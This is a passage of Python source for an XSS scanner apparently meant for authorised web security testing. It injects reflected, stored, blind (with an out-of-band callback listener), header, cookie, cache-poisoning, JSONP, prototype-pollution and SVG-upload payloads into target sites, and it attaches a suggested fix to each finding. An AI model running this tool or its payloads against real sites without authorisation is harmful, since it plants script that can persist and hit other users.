# postMessage patterns
PM_LISTENERS = [r"addEventListener\s*\(\s*['\"]message['\"]", r"window\.onmessage\s*=", r"self\.addEventListener\s*\(\s*['\"]message['\"]"]
PM_ORIGIN    = [r"event\.origin", r"message\.origin", r"\.origin\s*[=!]=="]
PM_DATA      = [r"event\.data", r"e\.data", r"msg\.data"]

# Framework fingerprints
FRAMEWORKS = {
    "AngularJS" : ([r"ng-app", r"ng-controller", r"angular\.module", r"ng-version", r"angularjs"],
                   "{{constructor.constructor('alert(1)')()}}", "Upgrade to Angular 2+; never embed user input in templates"),
    "Vue.js"    : ([r"new Vue\s*\(", r"createApp\s*\(", r"v-bind", r"v-html", r"vue\.js"],
                   "{{7*7}} in v-html sink", "Never use v-html with unsanitized input; use v-text"),
    "React"     : ([r"dangerouslySetInnerHTML", r"ReactDOM\.render", r"createRoot", r"react\.js"],
                   "dangerouslySetInnerHTML with user input", "Replace with DOMPurify; use textContent"),
    "jQuery"    : ([r"\$\.parseHTML", r"jQuery\.parseHTML", r"\.html\s*\(", r"\.append\s*\("],
                   "$(userInput) or .html(userInput)", "Use .text() not .html(); sanitize with DOMPurify"),
    "Handlebars": ([r"Handlebars\.compile", r"\.hbs\b", r"\{\{#if\b", r"\{\{#each\b"],
                   "{{7*7}}", "Precompile templates; use triple-stash {{{x}}} only when safe"),
}

# Prototype pollution patterns
PP_SOURCES = [r"__proto__", r"constructor\[", r"\[.constructor.\]", r"prototype\s*\["]
PP_GADGETS = [r"\$\.extend", r"Object\.assign", r"merge\s*\(", r"deepMerge", r"_.merge", r"deep.*copy", r"\.extend\s*\("]

# DOM clobbering gadgets
CLOBBER_GAD = [r"window\.\w+\s*\|\|", r"self\.\w+\s*\|\|", r"top\.\w+\s*\|\|", r"document\.\w+\s*\|\|"]

# JSONP
JSONP_RE = re.compile(r'(?:callback|jsonp|cb|fn|handler|jsonCallback)\s*=\s*([^&\s"\'<>]+)', re.I)

# PDF generation indicators
PDF_INDICATORS = [r"wkhtmltopdf", r"phantomjs", r"puppeteer", r"pdf\.js", r"pdfkit", r"fpdf",
                  r"jspdf", r"weasyprint", r"dompdf", r"reportlab", r"mpdf",
                  r"pdf_generator", r"generate_pdf", r"export.*pdf", r"download.*pdf"]

# Markdown rendering indicators
MD_INDICATORS = [r"marked\b", r"showdown\b", r"markdown-it", r"commonmark", r"remark\b",
                 r"micromark", r"pandoc", r"marked\.parse", r"renderMarkdown"]

# Open redirect params (curated from OWASP + bug bounty experience)
REDIRECT_PARAMS = [
    "redirect","return","returnUrl","return_url","next","goto","url","target",
    "dest","destination","redir","redirect_uri","redirect_url","checkout_url",
    "continue","forward","location","jump","link","ref","referrer","site","to",
    "out","go","path","page","view","load","open","show","navigate","fallback",
    "back","exit","login","logout","success","cancel","after","callback","done",
    "from","through","via","proceed","then","nextpage","returnto","retour",
]

# Cache indicator headers
CACHE_HDRS = ["X-Cache","CF-Cache-Status","X-Drupal-Cache","Surrogate-Control","Age","X-Varnish","X-Cache-Hits","Fastly-Cache"]

# Security headers audit
SEC_HEADERS = {
    "Content-Security-Policy"     :("MEDIUM","No CSP — XSS executes freely; browser has no script allowlist","Add strict CSP with nonces or hashes for every script"),
    "X-XSS-Protection"            :("INFO",  "X-XSS-Protection absent (deprecated but relevant for older browsers)","Add: X-XSS-Protection: 1; mode=block"),
    "X-Content-Type-Options"      :("LOW",   "Missing — MIME sniffing may enable XSS via file upload endpoints","Add: X-Content-Type-Options: nosniff"),
    "X-Frame-Options"             :("LOW",   "Missing — clickjacking possible, can chain with XSS","Add: X-Frame-Options: DENY"),
    "Strict-Transport-Security"   :("LOW",   "HSTS missing — HTTPS downgrade enables MITM script injection","Add: Strict-Transport-Security: max-age=31536000"),
    "Referrer-Policy"             :("INFO",  "Missing — URL including sensitive params may leak to third parties","Add: Referrer-Policy: strict-origin-when-cross-origin"),
    "Permissions-Policy"          :("INFO",  "Missing — browser features unrestricted","Add Permissions-Policy header restricting unneeded features"),
    "Cross-Origin-Opener-Policy"  :("INFO",  "COOP missing — cross-origin window.opener access possible","Add: Cross-Origin-Opener-Policy: same-origin"),
    "Cross-Origin-Resource-Policy":("INFO",  "CORP missing — cross-origin resource embedding possible","Add: Cross-Origin-Resource-Policy: same-origin"),
}

# ══════════════════════════════════════════════════════════════════════════════════════
#  FINDING
# ══════════════════════════════════════════════════════════════════════════════════════
class Finding:
    _seq = 0
    def __init__(self, vuln_type, severity, url, param, payload, evidence, detail, fix=""):
        Finding._seq += 1
        self.id=Finding._seq; self.vuln_type=vuln_type; self.severity=severity
        self.url=url; self.param=param; self.payload=payload
        self.evidence=(evidence or "")[:500]; self.detail=detail; self.fix=fix
        self.ts=datetime.now().isoformat()
    def d(self): return self.__dict__

# ══════════════════════════════════════════════════════════════════════════════════════
#  OAST LISTENER
# ══════════════════════════════════════════════════════════════════════════════════════
class OAST:
    hits=[]; srv=None
    @classmethod
    def start(cls, port):
        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                OAST.hits.append({"ts":datetime.now().isoformat(),"path":self.path,
                    "ip":self.client_address[0],"ua":self.headers.get("User-Agent","")})
                self.send_response(200); self.end_headers()
                self.wfile.write(b"/*sharingan*/")
            def log_message(self,*a): pass
        try:
            cls.srv=http.server.HTTPServer(("0.0.0.0",port),H)
            threading.Thread(target=cls.srv.serve_forever,daemon=True).start()
            return True
        except: return False
    @classmethod
    def stop(cls):
        if cls.srv: cls.srv.shutdown()

# ══════════════════════════════════════════════════════════════════════════════════════
#  SHARINGAN SCANNER
# ══════════════════════════════════════════════════════════════════════════════════════
class Sharingan:
    def __init__(self, target, opts):
        self.target=target; self.opts=opts
        self.findings=[]; self.crawled=set()
        self.lock=threading.Lock(); self.n=0; self.waf=False
        self._m=''.join(random.choices(string.ascii_lowercase,k=9))

        s=requests.Session(); s.verify=False; s.timeout=opts.timeout
        s.headers.update({"User-Agent":opts.user_agent or "Mozilla/5.0 (Sharingan/Madara XSS; authorized)",
            "Accept":"text/html,application/xhtml+xml,*/*;q=0.9",
            "Accept-Language":"en-US,en;q=0.9","Accept-Encoding":"gzip, deflate"})
        if opts.cookie: s.headers["Cookie"]=opts.cookie
        for h in (opts.headers or []):
            if ":"in h:
                k,v=h.split(":",1); s.headers[k.strip()]=v.strip()
        self.s=s
        self.cb=opts.callback or f"127.0.0.1:{opts.lport}"
        if opts.blind and not opts.callback:
            ok=OAST.start(opts.lport)
            print(f"  {C}[OAST]{RS} Listener {'started' if ok else 'FAILED'} → :{opts.lport}")

    # ── helpers ──────────────────────────────────────────────────────────────────────
    def _get(self, url, hdrs=None, **kw):
        try:
            r=self.s.get(url,headers=hdrs,allow_redirects=True,**kw)
            if r.status_code in(403,406,429,503):
                with self.lock: self.waf=True
            return r
        except: return None

    def _post(self, url, data=None, json_=None, hdrs=None, **kw):
        try:
            r=self.s.post(url,data=data,json=json_,headers=hdrs,allow_redirects=True,**kw)
            if r.status_code in(403,406,429,503):
                with self.lock: self.waf=True
            return r
        except: return None

    def _add(self, **kw):
        f=Finding(**kw)
        with self.lock: self.findings.append(f)
        col=SCOL.get(f.severity,W)
        print(f"\n  {col}[{f.severity}]{RS} {BR}{f.vuln_type}{RS}")
        print(f"  {C}URL    {RS}: {f.url[:120]}")
        if f.param not in("","N/A","JavaScript"): print(f"  {C}Param  {RS}: {f.param}")
        print(f"  {C}Payload{RS}: {f.payload[:100]}")
        print(f"  {C}Detail {RS}: {f.detail}")
        if f.fix: print(f"  {G}Fix    {RS}: {f.fix}")

    def _t(self):
        with self.lock: self.n+=1

    def _hit(self, text, payload):
        if not text: return False
        return any(v in text for v in [payload,quote(payload),
            payload.replace("<","&lt;").replace(">","&gt;"),payload.lower()])

    def _params(self, url):
        return parse_qs(urlparse(url).query,keep_blank_values=True)

    def _inject(self, url, param, val):
        p=urlparse(url); q=parse_qs(p.query,keep_blank_values=True)
        q[param]=[val]
        return urlunparse(p._replace(query=urlencode(q,doseq=True)))

    def _ctx(self, html, marker):
        if not html or marker not in html: return "none"
        i=html.find(marker); before=html[max(0,i-300):i]
        if re.search(r"<script[^>]*>(?:(?!</script>).)*$",before,re.S|re.I): return "script"
        if re.search(r"(?:href|src|action)\s*=\s*[\"'][^\"']*$",before,re.I): return "url"
        if re.search(r"style\s*=\s*[\"'][^\"']*$",before,re.I): return "css"
        if re.search(r"=\s*[\"'][^\"']*$",before): return "attr"
        if re.search(r"<style[^>]*>(?:(?!</style>).)*$",before,re.S|re.I): return "css"
        if "{{" in before[-80:] or "${" in before[-80:]: return "template"
        return "html"

    def _ctx_payloads(self, ctx):
        base=P["reflected"]+P["filter_bypass"]+P["polyglot"]+P["encoding"]
        if ctx=="script":   return P["js_context"]+base
        if ctx=="attr":     return P["attr_context"]+base
        if ctx=="url":      return P["attr_context"]+P["open_redirect"]+base
        if ctx=="template": return P["csti"]+base
        if ctx=="css":      return P["encoding"]+base
        if self.waf:        return P["waf_bypass"]+P["encoding"]+base
        return base+P["waf_bypass"]

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 01 — REFLECTED XSS (context-aware)
    # ════════════════════════════════════════════════════════════════════════
    def v01_reflected(self, url):
        params=self._params(url)
        if not params: return
        for param in params:
            marker=f"SHR{self._m}"
            r=self._get(self._inject(url,param,marker))
            ctx=self._ctx(getattr(r,"text",""),marker)
            if ctx=="none": continue
            print(f"    {Y}[~]{RS} '{param}' reflects in [{ctx}] — launching payloads")
            for payload in self._ctx_payloads(ctx):
                self._t()
                r=self._get(self._inject(url,param,payload))
                if not r: continue
                if self._hit(r.text,payload):
                    sev="CRITICAL" if any(x in payload for x in ["alert(","onerror=","onload="]) else "HIGH"
                    self._add(vuln_type=f"Reflected XSS [{ctx} context]",severity=sev,
                        url=self._inject(url,param,payload),param=param,payload=payload,
                        evidence=r.text[:400],
                        detail=f"Payload reflected unescaped in {ctx} context via param '{param}'",
                        fix="Context-sensitive output encoding (HTML/JS/attr/URL); enforce CSP nonce")
                    if self.opts.stop_on_first: return
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 02 — PATH-BASED XSS
    # ════════════════════════════════════════════════════════════════════════
    def v02_path(self, url):
        for payload in P["reflected"][:10]+P["filter_bypass"][:6]:
            self._t()
            test=url.rstrip("/")+"/"+quote(payload,safe="")
            r=self._get(test)
            if r and self._hit(r.text,payload):
                self._add(vuln_type="Path-Based Reflected XSS",severity="HIGH",
                    url=test,param="URL path",payload=payload,evidence=r.text[:300],
                    detail="Payload in URL path segment reflected unescaped in response",
                    fix="URL-decode + HTML-encode path segments before rendering")
                break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 03 — STORED XSS via Forms
    # ════════════════════════════════════════════════════════════════════════
    def v03_stored(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        for form in soup.find_all("form"):
            action=urljoin(url,form.get("action",url))
            method=form.get("method","get").lower()
            inputs=form.find_all(["input","textarea","select"])
            base={i.get("name"):i.get("value","sharingan") for i in inputs if i.get("name")}
            for inp in inputs:
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","image","reset","file","hidden","checkbox","radio"): continue
                for payload in P["reflected"][:12]+P["filter_bypass"][:8]+P["mxss"][:5]+P["csti"][:4]+P["second_order"][:5]:
                    self._t()
                    data=dict(base); data[name]=payload
                    resp=self._post(action,data=data) if method=="post" else self._get(action,params=data)
                    if resp and self._hit(resp.text,payload):
                        sev="CRITICAL" if method=="post" else "HIGH"
                        vt="Stored XSS (POST Form)" if method=="post" else "Reflected XSS (GET Form)"
                        self._add(vuln_type=vt,severity=sev,url=action,param=name,payload=payload,
                            evidence=resp.text[:400],
                            detail=f"Field '{name}' reflects payload via {method.upper()} — may persist in database",
                            fix="Sanitize on input; context-encode on output; parameterised rendering")
                        if self.opts.stop_on_first: return
                        break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 04 — JSON API XSS (REST/GraphQL)
    # ════════════════════════════════════════════════════════════════════════
    def v04_json_api(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        parsed=urlparse(url)
        candidates=[urljoin(url,f.get("action",url)) for f in soup.find_all("form")
                    if any(x in(f.get("action","") or "") for x in["/api/",".json","graphql"])]
        candidates+=[urlunparse(parsed._replace(path="/api"+parsed.path)),
                     urlunparse(parsed._replace(path=parsed.path.rstrip("/")+".json"))]
        for endpoint in candidates[:4]:
            for payload in P["json_xss"][:5]:
                self._t()
                body={"q":payload,"query":payload,"name":payload,"value":payload,"input":payload}
                resp=self._post(endpoint,json_=body,
                    hdrs={"Content-Type":"application/json","Accept":"application/json"})
                if resp and self._hit(resp.text,payload):
                    self._add(vuln_type="JSON API XSS (REST/GraphQL)",severity="HIGH",
                        url=endpoint,param="JSON body field",payload=payload,
                        evidence=resp.text[:300],
                        detail="XSS payload in JSON response — confirm if rendered in frontend DOM",
                        fix="Sanitize API response values; use textContent not innerHTML on client")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 05 — DOM STATIC ANALYSIS
    # ════════════════════════════════════════════════════════════════════════
    def v05_dom_static(self, url):
        r=self._get(url)
        if not r: return
        html=r.text
        soup=BeautifulSoup(html,"html.parser")
        js="\n".join(t.string or "" for t in soup.find_all("script") if not t.get("src"))
        base_domain=urlparse(url).netloc
        for tag in soup.find_all("script",src=True):
            src=urljoin(url,tag["src"])
            if urlparse(src).netloc==base_domain:
                ext=self._get(src)
                if ext: js+="\n"+ext.text
        sources=[s for s in DOM_SOURCES if re.search(s,js)]

        for sev,pats in DOM_SINKS.items():
            for pat in pats:
                if re.search(pat,js) and sources:
                    self._add(vuln_type=f"DOM XSS — {sev} Sink Taint Flow",severity=sev,
                        url=url,param="JavaScript",payload="N/A (static analysis)",
                        evidence=f"Sources: {sources[:3]} → Sink: {pat}",
                        detail=f"User-controlled source flows to dangerous sink: {pat}",
                        fix="Never pass user input to innerHTML/eval/document.write; use textContent")
                    break

        # postMessage
        listeners=[p for p in PM_LISTENERS if re.search(p,js)]
        has_origin=any(re.search(p,js) for p in PM_ORIGIN)
        has_sink=any(re.search(p,js) for s,pats in DOM_SINKS.items() for p in pats if s=="CRITICAL")
        unsafe_d=any(re.search(p,js) for p in PM_DATA)
        if listeners and not has_origin and(has_sink or unsafe_d):
            self._add(vuln_type="postMessage XSS — Wildcard Origin (CRITICAL)",severity="HIGH",
                url=url,param="postMessage",payload="postMessage('<img src=x onerror=alert(1)>','*')",
                evidence=f"Listeners: {listeners}; no origin check; data→sink",
                detail="addEventListener('message') without event.origin check — attacker iframe can inject",
                fix="if (event.origin !== 'https://trusted.com') return;")
        elif listeners and not has_origin:
            self._add(vuln_type="postMessage — Missing Origin Validation",severity="MEDIUM",
                url=url,param="postMessage",payload="N/A",evidence=str(listeners),
                detail="postMessage listener exists without origin check",
                fix="Whitelist allowed origins with strict equality")

        # Prototype pollution
        pp_s=any(re.search(p,js) for p in PP_SOURCES)
        pp_g=any(re.search(p,js) for p in PP_GADGETS)
        if pp_s or pp_g:
            self._add(vuln_type="Prototype Pollution → DOM XSS Risk",severity="MEDIUM",
                url=url,param="JavaScript",payload="?__proto__[transport_url]=data:,alert(1)",
                evidence=f"PP sources: {pp_s}, gadgets: {pp_g}",
                detail="Prototype pollution patterns — may chain to DOM XSS via gadget (Intigriti 2024)",
                fix="Object.freeze(Object.prototype); block __proto__/constructor/prototype in merge functions")

        # DOM clobbering
        for pat in CLOBBER_GAD:
            if re.search(pat,js):
                self._add(vuln_type="DOM Clobbering → XSS Risk",severity="LOW",
                    url=url,param="JavaScript",payload="<a id=x href=javascript:alert(1)>",
                    evidence=f"Pattern: {pat}",
                    detail="window.var || pattern — attacker can clobber via id= attribute injection",
                    fix="Use const/let; don't rely on DOM element IDs as global variables")
                break

        # Framework detection
        for fw,(pats,payload,fix) in FRAMEWORKS.items():
            if any(re.search(p,html,re.I) for p in pats):
                self._add(vuln_type=f"Framework Risk: {fw}",severity="INFO",
                    url=url,param=fw,payload=payload,evidence=f"Detected: {fw}",
                    detail=f"{fw} detected — verify no user data flows into unsafe rendering functions",fix=fix)

        # PDF generation indicators (Server-Side XSS risk)
        if any(re.search(p,html,re.I) for p in PDF_INDICATORS):
            self._add(vuln_type="Server-Side XSS Risk — PDF Generator Detected",severity="INFO",
                url=url,param="PDF generator",payload="<script>document.write(document.location)</script>",
                evidence="PDF generation library/endpoint detected",
                detail="PDF generator detected — test HTML injection into any fields that appear in generated PDFs (PortSwigger, HackerOne real bugs)",
                fix="Sanitize all user input before injecting into PDF templates; use text-only fields where possible")

        # Markdown rendering indicators
        if any(re.search(p,html,re.I) for p in MD_INDICATORS):
            self._add(vuln_type="Markdown Renderer Detected — XSS Risk",severity="INFO",
                url=url,param="Markdown renderer",payload="[x](javascript:alert(1))",
                evidence="Markdown library detected in page JS",
                detail="Markdown renderer detected — test link/image syntax for javascript: URI and raw HTML injection (Snyk CVE-2024-21535)",
                fix="Configure marked/showdown/etc to disallow raw HTML and sanitize href values; use allowedSchemes allowlist")

        # XSSI detection — check if JS files expose dynamic data
        for tag in soup.find_all("script",src=True):
            src=urljoin(url,tag["src"])
            if urlparse(src).netloc==base_domain:
                resp_auth=self._get(src)
                # Try without cookies
                try:
                    resp_noauth=requests.get(src,verify=False,timeout=self.opts.timeout,
                        headers={"User-Agent":"Mozilla/5.0"})
                    if resp_auth and resp_noauth:
                        auth_len=len(resp_auth.text); noauth_len=len(resp_noauth.text)
                        if abs(auth_len-noauth_len)>100:
                            self._add(vuln_type="XSSI — Dynamic JS Data Leak (Cross-Site Script Inclusion)",
                                severity="MEDIUM",url=src,param="Script src",
                                payload="<script src='"+src+"'></script>",
                                evidence=f"Auth response: {auth_len} bytes vs no-auth: {noauth_len} bytes",
                                detail="JS file responds differently with/without auth — may expose sensitive data to cross-origin script inclusion (HackTricks XSSI)",
                                fix="Return JSON not JS for authenticated data; require CSRF token; check CORS headers")
                except: pass

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 06 — DOM DYNAMIC (fragment/query injection)
    # ════════════════════════════════════════════════════════════════════════
    def v06_dom_dynamic(self, url):
        for payload in P["dom"]:
            self._t()
            if payload.startswith("#"):
                test=url.split("#")[0]+payload
            else:
                sep="&" if "?" in url else "?"
                test=url+sep+quote(payload,safe="=&?")
            r=self._get(test)
            if r:
                clean=payload.lstrip("#?").split("=")[-1]
                if clean in r.text or unquote(clean) in r.text:
                    self._add(vuln_type="DOM XSS — Fragment/Query Injection",severity="HIGH",
                        url=test,param="URL fragment / query",payload=payload,
                        evidence=r.text[:300],
                        detail="URL fragment or query string reflected server-side into DOM context",
                        fix="Do not render URL hash/query as HTML; sanitize client-side DOM writes")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 07 — BLIND XSS (OAST)
    # ════════════════════════════════════════════════════════════════════════
    def v07_blind(self, url):
        if not self.opts.blind: return
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        for form in soup.find_all("form"):
            if form.get("method","get").lower()!="post": continue
            action=urljoin(url,form.get("action",url))
            inputs=form.find_all(["input","textarea"])
            base={i.get("name"):i.get("value","x") for i in inputs if i.get("name")}
            for inp in inputs:
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","hidden"): continue
                for tpl in P["blind"][:4]:
                    payload=tpl.replace("{CB}",self.cb)
                    self._t()
                    data=dict(base); data[name]=payload
                    self._post(action,data=data)
            self._add(vuln_type="Blind XSS Payloads Injected (OAST)",severity="INFO",
                url=action,param="POST form fields",payload=f"→ {self.cb}",evidence="",
                detail="Blind XSS payloads sent to all POST text fields; monitor OAST listener for deferred execution in admin panels",
                fix="If callback received = CRITICAL; trace injection field immediately")

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 08 — SECOND-ORDER XSS
    # ════════════════════════════════════════════════════════════════════════
    def v08_second_order(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        profile_forms=[f for f in soup.find_all("form") if any(
            x in(f.get("action","") or "").lower()
            for x in["profile","account","settings","user","edit","update"])]
        for form in profile_forms:
            action=urljoin(url,form.get("action",url))
            inputs=form.find_all(["input","textarea"])
            base={i.get("name"):i.get("value","x") for i in inputs if i.get("name")}
            for inp in inputs:
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","hidden"): continue
                for payload in P["second_order"][:5]:
                    self._t()
                    data=dict(base); data[name]=payload
                    self._post(action,data=data)
                    base_url=f"{urlparse(url).scheme}://{urlparse(url).netloc}"
                    for vp in["/profile","/account","/user","/me","/settings/profile","/dashboard"]:
                        rv=self._get(base_url+vp)
                        if rv and self._hit(rv.text,payload):
                            self._add(vuln_type="Second-Order XSS (Stored→Delayed Render)",severity="CRITICAL",
                                url=base_url+vp,param=name,payload=payload,evidence=rv.text[:300],
                                detail=f"Payload stored via '{action}', triggered on '{vp}' — classic second-order stored XSS",
                                fix="Sanitize on output, not just input; encode all stored user data when rendering")
                            break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 09 — HEADER-BASED XSS (16 headers)
    # ════════════════════════════════════════════════════════════════════════
    def v09_headers(self, url):
        hdrs_list=["Referer","X-Forwarded-For","X-Forwarded-Host","X-Original-URL",
            "X-Rewrite-URL","User-Agent","True-Client-IP","CF-Connecting-IP",
            "X-Real-IP","X-Host","Forwarded","Origin","Via","Accept-Language",
            "X-Api-Version","X-Custom-IP-Authorization"]
        for hdr in hdrs_list:
            for payload in P["header"]:
                self._t()
                try:
                    r=self.s.get(url,headers={hdr:payload},timeout=self.opts.timeout,verify=False)
                    if r and self._hit(r.text,payload):
                        self._add(vuln_type="Header-Based XSS",severity="HIGH",
                            url=url,param=f"Header: {hdr}",payload=payload,
                            evidence=r.text[:300],
                            detail=f"Value of '{hdr}' reflected unescaped in response body",
                            fix=f"HTML-encode '{hdr}' value before reflecting; never trust HTTP headers")
                        break
                except: pass

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 10 — COOKIE-BASED XSS
    # ════════════════════════════════════════════════════════════════════════
    def v10_cookie(self, url):
        r=self._get(url)
        if not r: return
        cnames=list(self.s.cookies.keys()) or ["session","user","lang","id","pref","token","theme","name"]
        for cname in cnames[:8]:
            for payload in P["reflected"][:6]:
                self._t()
                jar=requests.cookies.RequestsCookieJar()
                for k,v in self.s.cookies.items(): jar.set(k,v)
                jar.set(cname,payload)
                try:
                    r2=self.s.get(url,cookies=jar,timeout=self.opts.timeout,verify=False)
                    if r2 and self._hit(r2.text,payload):
                        self._add(vuln_type="Cookie-Based XSS",severity="HIGH",
                            url=url,param=f"Cookie: {cname}",payload=payload,
                            evidence=r2.text[:300],
                            detail=f"Cookie '{cname}' value reflected unescaped in response",
                            fix="Encode cookie values before reflecting; HttpOnly + Secure flags")
                        break
                except: pass

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 11 — WEB CACHE POISONING → XSS
    # ════════════════════════════════════════════════════════════════════════
    def v11_cache(self, url):
        targets={"X-Forwarded-Host":f"sharingan-{self._m}.evil.com",
                 "X-Forwarded-For":"<script>alert(1)</script>",
                 "X-Original-URL":f"/xss?x=<script>alert(1)</script>",
                 "X-Rewrite-URL":f"/xss?x=<script>alert(1)</script>"}
        for hdr,val in targets.items():
            self._t()
            buster=f"cb={self._m}"; test=url+("&" if "?" in url else "?")+buster
            try:
                r=self.s.get(test,headers={hdr:val},timeout=self.opts.timeout,verify=False)
                if not r: continue
                if self._m in r.text or self._hit(r.text,val):
                    cached=any(h in r.headers for h in CACHE_HDRS)
                    self._add(vuln_type="Web Cache Poisoning → XSS",severity="HIGH" if cached else "MEDIUM",
                        url=test,param=f"Header: {hdr}",payload=val,evidence=r.text[:300],
                        detail=f"'{hdr}' reflected"+(" + cache hit = stored XSS for ALL users!" if cached else ""),
                        fix="Exclude unkeyed headers from cache key; sanitize before reflection")
            except: pass

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 12 — JSONP ENDPOINT XSS
    # ════════════════════════════════════════════════════════════════════════
    def v12_jsonp(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        candidates=[]
        for tag in soup.find_all("script",src=True):
            if JSONP_RE.search(tag["src"]): candidates.append(urljoin(url,tag["src"]))
        if JSONP_RE.search(url): candidates.append(url)
        for src in candidates:
            for payload in ["alert(1)//","alert(document.domain)//"]+P["json_xss"][:3]:
                self._t()
                test=JSONP_RE.sub(f"callback={payload}",src)
                r2=self._get(test)
                if r2 and payload.split("(")[0].split("`")[0].strip() in r2.text:
                    self._add(vuln_type="JSONP Callback XSS",severity="HIGH",
                        url=test,param="callback",payload=payload,evidence=r2.text[:200],
                        detail="JSONP endpoint reflects arbitrary callback name — script execution",
                        fix="Whitelist callbacks: ^[a-zA-Z_$][a-zA-Z0-9_$.]*$")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 13 — OPEN REDIRECT → XSS
    # ════════════════════════════════════════════════════════════════════════
    def v13_redirect(self, url):
        params=self._params(url)
        redir_p=[p for p in params if p.lower() in REDIRECT_PARAMS]
        r=self._get(url)
        if r:
            for p in REDIRECT_PARAMS:
                if f'name="{p}"' in r.text.lower() or f"name='{p}'" in r.text.lower():
                    redir_p.append(p)
        for param in set(redir_p):
            for payload in P["open_redirect"]:
                self._t()
                r2=self._get(self._inject(url,param,payload))
                if r2:
                    loc=r2.headers.get("Location","")
                    if "javascript:" in loc.lower() or payload in r2.text:
                        self._add(vuln_type="Open Redirect → XSS (javascript: URI)",severity="HIGH",
                            url=self._inject(url,param,payload),param=param,payload=payload,
                            evidence=loc or r2.text[:200],
                            detail=f"Redirect param '{param}' accepts javascript: URI — browser executes JS",
                            fix="Allowlist redirect destinations; reject javascript:/data: schemes")
                        break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 14 — PROTOTYPE POLLUTION → DOM XSS
    # ════════════════════════════════════════════════════════════════════════
    def v14_proto_pollution(self, url):
        for frag in P["prototype_pollution"]:
            self._t()
            sep="&" if "?" in url else "?"
            test=url+sep+frag.lstrip("?")
            r=self._get(test)
            if r and any(x in r.text for x in["alert(1)","transport_url","data:,alert","__proto__"]):
                self._add(vuln_type="Prototype Pollution → DOM XSS",severity="HIGH",
                    url=test,param="__proto__ / constructor",payload=frag,evidence=r.text[:300],
                    detail="Prototype pollution reflected — gadget chain may lead to DOM XSS (Intigriti 2024)",
                    fix="Object.freeze(Object.prototype); sanitize __proto__/constructor/prototype keys")
                break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 15 — CSTI
    # ════════════════════════════════════════════════════════════════════════
    def v15_csti(self, url):
        params=self._params(url)
        if not params: return
        for param in params:
            self._t()
            r=self._get(self._inject(url,param,"{{7*7}}"))
            if r and "49" in r.text:
                self._add(vuln_type="CSTI → XSS (Template Expression Evaluated)",severity="CRITICAL",
                    url=self._inject(url,param,"{{constructor.constructor('alert(1)')()}}"),
                    param=param,payload="{{constructor.constructor('alert(1)')()}}",
                    evidence="{{7*7}} evaluated to 49",
                    detail="Template expression executed — {{7*7}}=49 confirmed; sandbox escape = arbitrary JS",
                    fix="Never embed user input in Angular/Vue/Handlebars templates")

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 16 — MUTATION XSS (mXSS)
    # ════════════════════════════════════════════════════════════════════════
    def v16_mxss(self, url):
        params=self._params(url)
        if not params: return
        for param in list(params.keys())[:4]:
            for payload in P["mxss"]:
                self._t()
                r=self._get(self._inject(url,param,payload))
                if r and self._hit(r.text,payload):
                    self._add(vuln_type="Mutation XSS (mXSS) — DOMPurify Bypass Risk",severity="HIGH",
                        url=self._inject(url,param,payload),param=param,payload=payload,
                        evidence=r.text[:300],
                        detail="mXSS payload reflected — browser parser mutation may make this executable",
                        fix="Update DOMPurify to latest; use FORCE_BODY; test against mXSS vectors (Cure53)")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 17 — SVG UPLOAD XSS
    # ════════════════════════════════════════════════════════════════════════
    def v17_svg_upload(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        for form in soup.find_all("form"):
            action=urljoin(url,form.get("action",url))
            file_inps=[i for i in form.find_all("input") if i.get("type","").lower()=="file"]
            if not file_inps: continue
            for inp in file_inps:
                name=inp.get("name","file")
                for svg in P["svg_upload"]:
                    self._t()
                    files={name:("sharingan.svg",svg.encode(),"image/svg+xml")}
                    try:
                        resp=self.s.post(action,files=files,timeout=self.opts.timeout,verify=False)
                        if resp and("onload" in resp.text.lower() or "<script" in resp.text.lower()):
                            self._add(vuln_type="SVG Upload XSS (Stored CRITICAL)",severity="CRITICAL",
                                url=action,param=f"file:{name}",payload=svg[:60],evidence=resp.text[:300],
                                detail="Malicious SVG accepted and served — executes JS in any visitor's browser",
                                fix="Strip scripts from SVG via SVGo/DOMPurify; serve as text/plain or rasterize to PNG")
                            break
                    except: pass

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 18 — MARKDOWN / RICH TEXT XSS
    # ════════════════════════════════════════════════════════════════════════
    def v18_markdown(self, url):
        # Look for text areas / fields that hint at markdown rendering
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        md_hints=["markdown","rich-text","richtext","preview","comment","bio","description","about"]
        for form in soup.find_all("form"):
            action=urljoin(url,form.get("action",url))
            for inp in form.find_all(["input","textarea"]):
                name=inp.get("name","")
                if not name: continue
                if not any(h in name.lower() for h in md_hints): continue
                for payload in P["markdown"][:6]:
                    self._t()
                    base={i.get("name"):i.get("value","x") for i in form.find_all("input") if i.get("name")}
                    base[name]=payload
                    method=form.get("method","get").lower()
